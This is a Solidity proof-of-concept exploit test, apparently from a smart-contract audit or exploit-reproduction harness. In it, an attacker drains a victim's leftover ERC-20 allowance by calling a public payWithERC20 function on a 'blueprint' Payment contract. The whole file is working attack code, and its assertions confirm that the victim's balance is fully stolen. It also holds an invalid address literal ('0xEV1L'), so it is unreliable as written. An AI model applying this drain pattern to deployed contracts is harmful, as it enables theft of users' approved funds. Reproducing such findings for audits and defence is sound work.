// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L04_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xEV1L);

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(VICTIM, 1000e18);
    }

    function _victimCreatesAgent() internal {
        vm.startPrank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.createAgentWithToken(
            projectId, "ipfs://proposal", address(0), "app.crestal.network", address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        // victim approves far more than the create-agent cost and uses the protocol normally
        _victimCreatesAgent();

        // register before the attack funds move
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 victimBalBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBalBefore = mockToken.balanceOf(ATTACKER);

        // attacker drains the residual allowance directly via public payWithERC20
        vm.startPrank(ATTACKER);
        Payment(address(blueprint)).payWithERC20(
            address(mockToken), victimBalBefore - 10e18, VICTIM, ATTACKER
        );
        vm.stopPrank();

        uint256 stolen = mockToken.balanceOf(ATTACKER) - attackerBalBefore;
        assertTrue(stolen > 0, "no funds stolen");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim not fully drained");
        assertEq(stolen, victimBalBefore - 10e18, "unexpected stolen amount");
    }
}
